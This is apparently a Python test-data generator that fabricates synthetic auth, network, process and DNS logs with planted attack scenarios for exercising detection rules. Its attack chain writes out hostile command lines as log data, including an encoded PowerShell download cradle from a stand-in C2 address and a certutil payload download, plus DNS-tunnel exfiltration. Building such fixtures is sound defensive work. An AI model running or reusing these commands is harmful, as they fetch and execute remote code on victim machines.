"""Deterministic synthetic security logs for demos and tests.

Background noise: ~40 employees logging in during business hours from their usual
IP, the occasional mistyped password, and routine allowed network traffic.
Planted on top: a handful of attack scenarios, each designed to trigger specific
detection rules. All IPs are in documentation (RFC 5737) or private ranges and all
names are invented, so nothing resembles a real person or network.
"""

import random
from dataclasses import dataclass
from datetime import UTC, datetime, timedelta

FIRST = ["alex", "sam", "jordan", "taylor", "casey", "riley", "morgan", "jamie", "drew", "avery"]
LAST = ["nguyen", "patel", "garcia", "kim", "smith", "lopez", "chen", "brown", "silva", "ali"]
COUNTRIES = ["US", "US", "US", "US", "CA", "GB"]
UA = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/130.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_6) Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) Firefox/131.0",
]
SERVERS = ["10.0.1.10", "10.0.1.11", "10.0.2.20", "10.0.3.5"]
COMMON_PORTS = [443, 443, 443, 80, 22, 3389, 5432]

# Scenario actors. IOC_IP must be on the detection blocklist.
BRUTE_FORCE_IP = "203.0.113.45"
SPRAY_IP = "198.51.100.23"
SCAN_IP = "192.0.2.77"
SCAN_TARGET = "10.0.4.12"
IOC_IP = "203.0.113.66"


@dataclass
class SyntheticLog:
    rows: list[dict]
    scenarios: list[str]


def _iso(t: datetime) -> str:
    return t.astimezone(UTC).strftime("%Y-%m-%dT%H:%M:%SZ")


def generate(end: datetime | None = None, seed: int = 7, hours: int = 24) -> SyntheticLog:
    rng = random.Random(seed)  # noqa: S311 - reproducible demo data, not security-sensitive
    end = (end or datetime.now(UTC)).replace(microsecond=0)
    start = end - timedelta(hours=hours)
    rows: list[dict] = []

    def auth(t, user, ip, outcome, country="US", ua=None):
        rows.append(
            {
                "timestamp": _iso(t),
                "category": "auth",
                "action": "login",
                "outcome": outcome,
                "username": user,
                "src_ip": ip,
                "dst_ip": "10.0.0.5",
                "dst_port": 443,
                "protocol": "tcp",
                "user_agent": ua or rng.choice(UA),
                "country": country,
            }
        )

    def net(t, src, dst, port, outcome, country=""):
        rows.append(
            {
                "timestamp": _iso(t),
                "category": "network",
                "action": "connection",
                "outcome": outcome,
                "username": "",
                "src_ip": src,
                "dst_ip": dst,
                "dst_port": port,
                "protocol": "tcp",
                "user_agent": "",
                "country": country,
            }
        )

    # --- Background: normal employees -------------------------------------------------
    users = [f"{f[0]}{last}" for f in FIRST for last in LAST[:4]]  # 40 usernames
    home_ip = {u: f"10.20.{i // 250}.{(i % 250) + 2}" for i, u in enumerate(users)}
    home_country = {u: rng.choice(COUNTRIES) for u in users}
    day = start.replace(hour=0, minute=0, second=0)
    while day < end:
        for u in users:
            if rng.random() < 0.15:
                continue  # not everyone logs in every day
            t = day + timedelta(hours=rng.uniform(8, 18.5))
            if not (start <= t < end):
                continue
            if rng.random() < 0.08:  # a single typo, then success
                auth(
                    t - timedelta(seconds=rng.randint(10, 40)),
                    u,
                    home_ip[u],
                    "failure",
                    home_country[u],
                )
            auth(t, u, home_ip[u], "success", home_country[u])
        day += timedelta(days=1)

    for _ in range(hours * 60):
        t = start + timedelta(seconds=rng.uniform(0, hours * 3600))
        src = rng.choice(list(home_ip.values()))
        net(t, src, rng.choice(SERVERS), rng.choice(COMMON_PORTS), "allowed")

    # Scenario timing: anchored relative to `end` so they land during the window.
    base = end - timedelta(hours=min(hours, 20))
    scenarios: list[str] = []

    # 1. Brute force (AUTH-001): 12 failures for one user from one IP in ~4 minutes.
    t = base + timedelta(hours=2, minutes=14)
    for i in range(12):
        auth(
            t + timedelta(seconds=i * 20),
            "admin",
            BRUTE_FORCE_IP,
            "failure",
            "RU",
            "python-requests/2.32",
        )
    scenarios.append("Brute force against the admin account from 203.0.113.45")

    # 2. Password spraying (AUTH-002) that succeeds (AUTH-003) from a new IP (AUTH-005).
    # These are the only planted *successful* logins, so keep them (and jdoe's baseline
    # login 2h earlier) out of the 00:00-05:00 UTC band; otherwise AUTH-004 would also
    # fire. Candidates are 6h apart, so a 5h band can block at most two of three.
    def clear_of_off_hours(at: datetime) -> bool:
        span = [at - timedelta(hours=2) + timedelta(minutes=m) for m in range(0, 131, 5)]
        return all(x.hour >= 5 for x in span)

    t = next(
        c
        for c in (base + timedelta(hours=h, minutes=3) for h in (6, 12, 0))
        if clear_of_off_hours(c)
    )
    targets = ["aknguyen", "spatel", "jdoe", "tkim", "rsilva", "cchen", "dlopez", "jdoe", "jdoe"]
    for i, victim in enumerate(targets):
        auth(t + timedelta(seconds=i * 35), victim, SPRAY_IP, "failure", "NL", "curl/8.4.0")
    auth(t + timedelta(minutes=6), "jdoe", SPRAY_IP, "success", "NL", "curl/8.4.0")
    scenarios.append("Password spray from 198.51.100.23 ending in a jdoe login")
    # jdoe's normal baseline login earlier, so the spray IP is "new".
    auth(t - timedelta(hours=2), "jdoe", "10.20.9.9", "success", "US")

    # 3. Port scan (NET-001) with many denied connections (NET-002).
    t = base + timedelta(hours=9, minutes=40)
    ports = rng.sample(range(1, 1024), 40)
    for i, port in enumerate(ports):
        outcome = "allowed" if port in (22, 80, 443) else "denied"
        net(t + timedelta(seconds=i * 3), SCAN_IP, SCAN_TARGET, port, outcome, "CN")
    scenarios.append("Port scan of 10.0.4.12 from 192.0.2.77")

    # 4. Off-hours privileged login (AUTH-004).
    t = (end - timedelta(days=1)).replace(hour=3, minute=12, second=0)
    if t < start:
        t += timedelta(days=1)
    if t < end:
        auth(t, "svc_backup", "10.20.200.10", "success", "US")
        scenarios.append("Off-hours login by svc_backup")

    # 5. Known-bad IP (IOC-001) making a few connections.
    t = base + timedelta(hours=12)
    for i in range(4):
        net(t + timedelta(minutes=i * 7), IOC_IP, "10.0.1.10", 443, "allowed", "RU")
    scenarios.append("Traffic from blocklisted IP 203.0.113.66")

    rows.sort(key=lambda r: r["timestamp"])
    return SyntheticLog(rows=rows, scenarios=scenarios)


# --- Host telemetry: Windows process/service events, DNS, and C2 traffic -------------

# Every field any synthetic row uses, so CSV writers get one consistent header.
ALL_FIELDS = [
    "timestamp",
    "category",
    "action",
    "outcome",
    "username",
    "src_ip",
    "dst_ip",
    "dst_port",
    "protocol",
    "user_agent",
    "country",
    "event_code",
    "host",
    "process_name",
    "parent_process",
    "command_line",
    "service_name",
    "query_name",
    "query_type",
    "response_code",
]

# The compromised workstation continues the sign-in story above: jdoe's account was
# taken over by password spraying, and jdoe's machine (whose address matches jdoe's
# baseline login) is then hit by a phishing document.
VICTIM_HOST = "WS-07"
VICTIM_IP = "10.20.9.9"
VICTIM_USER = "jdoe"
DGA_HOST, DGA_IP = "WS-03", "10.20.0.5"
C2_IP = "198.51.100.200"  # on the blocklist as botnet command and control
PAYLOAD_IP = "192.0.2.250"  # on the blocklist as a malware download host
TUNNEL_DOMAIN = "cdn-sync.example"

SYS32 = "C:\\Windows\\System32"
PS_EXE = f"{SYS32}\\WindowsPowerShell\\v1.0\\powershell.exe"
OFFICE = "C:\\Program Files\\Microsoft Office\\root\\Office16"
APPS = [
    f"{OFFICE}\\OUTLOOK.EXE",
    f"{OFFICE}\\WINWORD.EXE",
    f"{OFFICE}\\EXCEL.EXE",
    "C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe",
    "C:\\Program Files\\Microsoft\\Teams\\ms-teams.exe",
    f"{SYS32}\\notepad.exe",
]
# Look-alikes the rules must not flag: routine admin PowerShell and certutil use.
ADMIN_COMMANDS = [
    (PS_EXE, "powershell.exe -NoProfile -File C:\\Scripts\\inventory.ps1"),
    (PS_EXE, "powershell.exe Get-Service | Where-Object Status -eq Running"),
    (PS_EXE, "powershell.exe -ExecutionPolicy Bypass -File C:\\Program Files\\Vendor\\update.ps1"),
    (f"{SYS32}\\certutil.exe", "certutil -hashfile C:\\Installers\\vendor-setup.msi SHA256"),
    (f"{SYS32}\\cmd.exe", "cmd.exe /c ipconfig /all"),
]
BENIGN_DOMAINS = [
    "www.example.com",
    "mail.example.com",
    "login.example.org",
    "api.example.net",
    "updates.example.com",
    "teams.example.net",
    "files.example.org",
]
TYPOS = ["exmaple.com", "gooogle.example", "mial.example.com"]


def _b64_utf16(text: str) -> str:
    import base64

    return base64.b64encode(text.encode("utf-16-le")).decode()


def generate_host_telemetry(
    end: datetime | None = None, seed: int = 11, hours: int = 24
) -> SyntheticLog:
    """Windows process and service events, DNS queries and outbound traffic.

    Rows use ALL_FIELDS (blank where a field doesn't apply). Domains use the reserved
    .example and .test names, so nothing points at a real site.
    """
    import base64

    rng = random.Random(seed)  # noqa: S311 - reproducible demo data
    end = (end or datetime.now(UTC)).replace(microsecond=0)
    start = end - timedelta(hours=hours)
    rows: list[dict] = []

    def row(t: datetime, **fields) -> None:
        rows.append({f: "" for f in ALL_FIELDS} | {"timestamp": _iso(t)} | fields)

    def process(t, host, user, image, cmd, parent=f"{SYS32}\\explorer.exe"):
        row(
            t,
            category="process",
            event_code=4688,
            host=host,
            username=user,
            process_name=image,
            parent_process=parent,
            command_line=cmd,
        )

    def dns(t, src, name, qtype="A", rcode="NOERROR"):
        row(t, category="dns", src_ip=src, query_name=name, query_type=qtype, response_code=rcode)

    def connection(t, src, dst, port):
        row(
            t,
            category="network",
            action="connection",
            outcome="allowed",
            src_ip=src,
            dst_ip=dst,
            dst_port=port,
            protocol="tcp",
        )

    # --- Background ---------------------------------------------------------------
    hosts = [(f"WS-{i:02d}", f"10.20.0.{i + 1}", f"user{i:02d}") for i in range(1, 13)]
    hosts[6] = (VICTIM_HOST, VICTIM_IP, VICTIM_USER)
    for _ in range(hours * 15):
        host, ip, user = rng.choice(hosts)
        t = start + timedelta(seconds=rng.uniform(0, hours * 3600))
        process(t, host, user, rng.choice(APPS), "")
    for _ in range(hours):
        host, _ip, user = rng.choice(hosts)
        image, cmd = rng.choice(ADMIN_COMMANDS)
        process(start + timedelta(seconds=rng.uniform(0, hours * 3600)), host, user, image, cmd)
    for _ in range(hours * 60):
        _host, ip, _user = rng.choice(hosts)
        t = start + timedelta(seconds=rng.uniform(0, hours * 3600))
        if rng.random() < 0.15:  # content delivery hostnames: short, repetitive labels
            dns(t, ip, f"d{rng.randint(1, 40)}x.cdn.example.net")
        else:
            dns(t, ip, rng.choice(BENIGN_DOMAINS))
    for _ in range(hours // 2):  # the occasional typo that doesn't resolve
        _host, ip, _user = rng.choice(hosts)
        t = start + timedelta(seconds=rng.uniform(0, hours * 3600))
        dns(t, ip, rng.choice(TYPOS), rcode="NXDOMAIN")
    # A legitimate service install.
    row(
        start + timedelta(hours=1, minutes=5),
        category="service",
        event_code=7045,
        host="SRV-02",
        service_name="VendorBackupAgent",
        process_name='"C:\\Program Files\\Vendor\\Backup\\agent.exe" --service',
    )

    # --- Attack chain on WS-07 -----------------------------------------------------
    base = end - timedelta(hours=min(hours, 6))
    scenarios: list[str] = []

    t = base
    process(
        t,
        VICTIM_HOST,
        VICTIM_USER,
        f"{OFFICE}\\WINWORD.EXE",
        f'"{OFFICE}\\WINWORD.EXE" /n "C:\\Users\\jdoe\\Downloads\\Invoice_4471.docm"',
        parent=f"{OFFICE}\\OUTLOOK.EXE",
    )
    cradle = f"IEX (New-Object Net.WebClient).DownloadString('http://{C2_IP}/s.ps1')"
    process(
        t + timedelta(seconds=40),
        VICTIM_HOST,
        VICTIM_USER,
        PS_EXE,
        f"powershell.exe -nop -w hidden -enc {_b64_utf16(cradle)}",
        parent=f"{OFFICE}\\WINWORD.EXE",
    )
    scenarios.append("Phishing document on WS-07 starts hidden, encoded PowerShell")

    payload = "C:\\Users\\jdoe\\AppData\\Local\\Temp\\winupdate.exe"
    process(
        t + timedelta(minutes=2),
        VICTIM_HOST,
        VICTIM_USER,
        f"{SYS32}\\certutil.exe",
        f"certutil.exe -urlcache -split -f http://{PAYLOAD_IP}/winupdate.exe {payload}",
        parent=PS_EXE,
    )
    connection(t + timedelta(minutes=2, seconds=1), VICTIM_IP, PAYLOAD_IP, 80)
    scenarios.append("certutil downloads a payload from blocklisted 192.0.2.250")

    row(
        t + timedelta(minutes=4),
        category="service",
        event_code=7045,
        host=VICTIM_HOST,
        service_name="WinUpdateHelper",
        process_name="C:\\Users\\Public\\winupdate.exe",
    )
    scenarios.append("Persistence: service installed from C:\\Users\\Public")

    beacon_start = t + timedelta(minutes=5)
    for i in range(120):  # every ~60s for two hours, with small jitter
        connection(
            beacon_start + timedelta(seconds=i * 60 + rng.randint(-2, 2)), VICTIM_IP, C2_IP, 443
        )
    scenarios.append("WS-07 beacons to 198.51.100.200:443 every minute")

    # Rows of a fake export, so every chunk differs (exfiltrated data doesn't repeat).
    secret = "".join(f"row{n:03d},acct-{rng.randint(10000, 99999)},Q3-payroll;" for n in range(30))
    chunks = [
        base64.b32encode(secret[i : i + 30].encode()).decode().lower().rstrip("=")
        for i in range(0, len(secret), 30)
    ]
    tunnel_start = t + timedelta(hours=1)
    for i, chunk in enumerate(chunks):
        dns(
            tunnel_start + timedelta(seconds=i * 8),
            VICTIM_IP,
            f"{chunk[:48]}.{TUNNEL_DOMAIN}",
            qtype="TXT",
        )
    scenarios.append("Data exfiltration over DNS from WS-07 to cdn-sync.example")

    # --- A second infected machine trying generated domains -----------------------
    alphabet = "abcdefghijklmnopqrstuvwxyz0123456789"
    dga_start = base + timedelta(hours=2)
    for i in range(18):
        label = "".join(rng.choice(alphabet) for _ in range(rng.randint(14, 18)))
        dns(dga_start + timedelta(seconds=i * 20), DGA_IP, f"{label}.test", rcode="NXDOMAIN")
    scenarios.append("WS-03 looks up 18 generated domains that don't exist")

    rows.sort(key=lambda r: r["timestamp"])
    return SyntheticLog(rows=rows, scenarios=scenarios)
